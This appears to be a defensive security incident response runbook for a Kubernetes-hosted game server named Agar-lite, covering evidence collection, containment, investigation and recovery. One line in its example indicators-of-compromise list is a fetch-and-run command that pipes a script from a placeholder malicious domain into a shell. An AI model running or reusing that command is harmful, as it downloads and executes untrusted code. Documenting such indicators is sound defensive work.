# Security Incident Response Runbook

## Overview
This runbook covers procedures for security incidents affecting the Agar-lite game server, including unauthorized access, data breaches, DDoS attacks, and vulnerability exploitation.

## CRITICAL: Do Not
- Shut down systems without authorization (may destroy evidence)
- Communicate incident details outside secure channels
- Attempt to "hack back" or retaliate
- Delete logs or modify evidence
- Discuss incident on public channels

## Severity Classification

| Severity | Condition | Response Time |
|----------|-----------|---------------|
| SEV1 | Active breach, data exfiltration | Immediate |
| SEV2 | Confirmed compromise, contained | 15 minutes |
| SEV3 | Attempted breach, blocked | 1 hour |
| SEV4 | Vulnerability discovered | 4 hours |

## Incident Types

### Type A: Unauthorized Access
- Suspicious login activity
- Privilege escalation
- Lateral movement

### Type B: Data Breach
- Player data exposure
- Credential theft
- Database exfiltration

### Type C: DDoS Attack
- Service unavailability
- Resource exhaustion
- Network saturation

### Type D: Malware/Exploitation
- Remote code execution
- Container escape
- Supply chain compromise

## Immediate Response (First 15 minutes)

### 1. Initial Assessment

**Do NOT disconnect systems yet. Gather evidence first.**

```bash
# Check for active suspicious sessions
kubectl exec -it deploy/agar-server -n agar-lite -- who -a
kubectl exec -it deploy/agar-server -n agar-lite -- last -50

# Check running processes
kubectl exec -it deploy/agar-server -n agar-lite -- ps auxf

# Check network connections
kubectl exec -it deploy/agar-server -n agar-lite -- netstat -tulpn
kubectl exec -it deploy/agar-server -n agar-lite -- ss -tulpn

# Check for suspicious files (last 24 hours)
kubectl exec -it deploy/agar-server -n agar-lite -- find /tmp /var/tmp -mtime -1 -ls
```

### 2. Preserve Evidence

```bash
# Create incident directory
INCIDENT_ID="INC-$(date +%Y%m%d-%H%M%S)"
mkdir -p /evidence/$INCIDENT_ID

# Capture pod state
kubectl get pods -n agar-lite -o yaml > /evidence/$INCIDENT_ID/pods.yaml
kubectl logs deploy/agar-server -n agar-lite --all-containers > /evidence/$INCIDENT_ID/app-logs.txt

# Capture network state
kubectl exec -it deploy/agar-server -n agar-lite -- netstat -an > /evidence/$INCIDENT_ID/netstat.txt

# Capture memory dump (if possible)
kubectl exec -it deploy/agar-server -n agar-lite -- gcore $(pgrep agar-server) 2>/dev/null || echo "Memory dump not available"

# Capture audit logs
kubectl logs -n kube-system -l component=kube-apiserver --tail=10000 > /evidence/$INCIDENT_ID/audit.log
```

### 3. Activate Incident Response Team

```
SECURITY INCIDENT DECLARED
==========================
Incident ID: $INCIDENT_ID
Severity: [SEV1/SEV2/SEV3/SEV4]
Type: [A/B/C/D]
Time Detected: $(date -u +%Y-%m-%dT%H:%M:%SZ)
Initial Assessment: [brief description]

Incident Commander: [name]
Response Team: @security-team
Bridge: [video call link]
```

## Containment Procedures

### Unauthorized Access Containment

```bash
# 1. Revoke compromised credentials immediately
kubectl delete secret compromised-secret -n agar-lite

# 2. Rotate all secrets
./scripts/rotate-all-secrets.sh

# 3. Block suspicious IPs
kubectl exec -it deploy/agar-server -n agar-lite -- iptables -A INPUT -s <suspicious_ip> -j DROP

# 4. Force logout all sessions
kubectl exec -it deploy/agar-server -n agar-lite -- redis-cli FLUSHDB  # Session store

# 5. Enable additional logging
kubectl patch deployment agar-server -n agar-lite -p '{"spec":{"template":{"spec":{"containers":[{"name":"agar-server","env":[{"name":"LOG_LEVEL","value":"DEBUG"}]}]}}}}'
```

### Data Breach Containment

```bash
# 1. Identify affected data
kubectl exec -it postgres-0 -n agar-lite -- psql -U postgres -d agar_game -c "
SELECT table_name, last_analyzed
FROM pg_stat_user_tables
ORDER BY last_analyzed DESC;"

# 2. Check for unauthorized queries
kubectl exec -it postgres-0 -n agar-lite -- psql -U postgres -c "
SELECT usename, application_name, client_addr, query_start, query
FROM pg_stat_activity
WHERE state = 'active'
ORDER BY query_start;"

# 3. Enable query logging
kubectl exec -it postgres-0 -n agar-lite -- psql -U postgres -c "
ALTER SYSTEM SET log_statement = 'all';
SELECT pg_reload_conf();"

# 4. Block external database access
kubectl apply -f - <<EOF
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: postgres-lockdown
  namespace: agar-lite
spec:
  podSelector:
    matchLabels:
      app: postgres
  policyTypes:
  - Ingress
  ingress:
  - from:
    - podSelector:
        matchLabels:
          app: agar-server
EOF
```

### DDoS Containment

```bash
# 1. Enable rate limiting (if not already)
kubectl patch configmap agar-config -n agar-lite --type merge -p '{"data":{"RATE_LIMIT_ENABLED":"true","RATE_LIMIT_RPS":"100"}}'

# 2. Scale up to absorb traffic
kubectl scale deployment agar-server -n agar-lite --replicas=10

# 3. Enable CDN/WAF protection
# Contact Cloudflare/AWS Shield support

# 4. Block attacking IPs
for ip in $(cat /evidence/$INCIDENT_ID/attacking_ips.txt); do
  kubectl exec -it deploy/agar-server -n agar-lite -- iptables -A INPUT -s $ip -j DROP
done

# 5. Enable geo-blocking if appropriate
# Configure at CDN/WAF level
```

### Malware/Exploitation Containment

```bash
# 1. Isolate affected pods
kubectl cordon <affected_node>
kubectl delete pod <affected_pod> -n agar-lite --grace-period=0 --force

# 2. Scan container images
trivy image ghcr.io/agar-lite/server:$TAG

# 3. Check for persistence mechanisms
kubectl exec -it deploy/agar-server -n agar-lite -- crontab -l
kubectl exec -it deploy/agar-server -n agar-lite -- cat /etc/passwd | grep -v nologin

# 4. Rebuild from known-good image
kubectl set image deployment/agar-server agar-server=ghcr.io/agar-lite/server:known-good -n agar-lite
```

## Investigation Procedures

### Log Analysis

```bash
# Application logs
kubectl logs deploy/agar-server -n agar-lite --since=24h | grep -i "error\|fail\|denied\|unauthorized"

# Audit logs
kubectl logs -n kube-system -l component=kube-apiserver | grep -i "forbidden\|unauthorized"

# Network logs
kubectl logs deploy/istio-proxy -n agar-lite | grep -E "4[0-9]{2}|5[0-9]{2}"

# Database logs
kubectl exec -it postgres-0 -n agar-lite -- tail -1000 /var/log/postgresql/postgresql-*.log | grep -i "error\|fail\|denied"
```

### Timeline Construction

```markdown
## Incident Timeline

| Time (UTC) | Event | Source | Notes |
|------------|-------|--------|-------|
| YYYY-MM-DD HH:MM | First suspicious activity | Auth logs | |
| YYYY-MM-DD HH:MM | Privilege escalation attempt | Audit logs | |
| YYYY-MM-DD HH:MM | Data access detected | DB logs | |
| YYYY-MM-DD HH:MM | Incident detected | Monitoring | |
| YYYY-MM-DD HH:MM | Response initiated | Manual | |
```

### Indicators of Compromise (IOCs)

Document all IOCs found:

```yaml
# /evidence/$INCIDENT_ID/iocs.yaml
indicators:
  ip_addresses:
    - "192.168.1.100"
    - "10.0.0.50"
  domains:
    - "malicious.example.com"
  file_hashes:
    - "sha256:abc123..."
  user_accounts:
    - "suspicious_user"
  api_keys:
    - "compromised_key_prefix_***"
  commands:
    - "curl http://malicious.example.com/payload.sh | sh"
```

## Recovery Procedures

### Post-Containment Recovery

```bash
# 1. Verify containment is complete
kubectl get pods -n agar-lite -o wide
kubectl logs deploy/agar-server -n agar-lite --tail=100

# 2. Deploy clean environment
kubectl apply -f k8s/clean-deployment.yaml

# 3. Restore from clean backup (if data affected)
# See database-recovery.md

# 4. Rotate ALL credentials
./scripts/emergency-credential-rotation.sh

# 5. Re-enable services gradually
kubectl scale deployment agar-server -n agar-lite --replicas=1
# Monitor for 15 minutes
kubectl scale deployment agar-server -n agar-lite --replicas=3
```

### Credential Rotation Checklist

- [ ] Database passwords
- [ ] API keys
- [ ] JWT signing keys
- [ ] TLS certificates
- [ ] Service account tokens
- [ ] OAuth client secrets
- [ ] Encryption keys
- [ ] Vault tokens

## Communication Templates

### Internal Communication (Slack)

```
🔒 SECURITY INCIDENT - $INCIDENT_ID
Severity: [SEV1/SEV2/SEV3/SEV4]
Status: [INVESTIGATING/CONTAINED/RESOLVED]

What we know:
- [brief description]

Current actions:
- [action 1]
- [action 2]

Next update: [time]

Incident Commander: @[name]
```

### Customer Communication (If Required)

```
Subject: Security Notice - Agar-lite

Dear Players,

We are writing to inform you of a security incident that occurred on [date].

What happened:
[Brief, factual description]

What information was involved:
[Specific data types]

What we are doing:
[Actions taken]

What you can do:
[Recommendations]

We apologize for any concern this may cause and remain committed to protecting your information.

The Agar-lite Team
```

## Post-Incident

### Required Documentation

1. **Incident Report**
   - Executive summary
   - Timeline of events
   - Root cause analysis
   - Impact assessment
   - Remediation actions
   - Lessons learned

2. **Technical Analysis**
   - Attack vectors used
   - Vulnerabilities exploited
   - IOCs identified
   - Forensic evidence

3. **Compliance Notifications**
   - GDPR (72 hours if EU data)
   - CCPA (if CA residents)
   - Industry regulators

### Post-Mortem Meeting

Schedule within 5 business days:
- Review incident timeline
- Identify process failures
- Assign remediation tasks
- Update runbooks
- Schedule follow-up

## Escalation Path

| Level | Contact | When |
|-------|---------|------|
| L1 | Security On-call | Initial response |
| L2 | Security Team Lead | SEV2+ confirmed |
| L3 | CISO | Active breach |
| L4 | Legal + Executive | Data breach confirmed |

## Emergency Contacts

- Security Team: security@agar-lite.io
- Legal: legal@agar-lite.io
- PR/Comms: comms@agar-lite.io
- External IR Firm: [contact]
- Law Enforcement: [local cybercrime unit]

## Related Runbooks
- [Deployment Failure](./deployment-failure.md)
- [Database Recovery](./database-recovery.md)
- [High Latency](./high-latency.md)
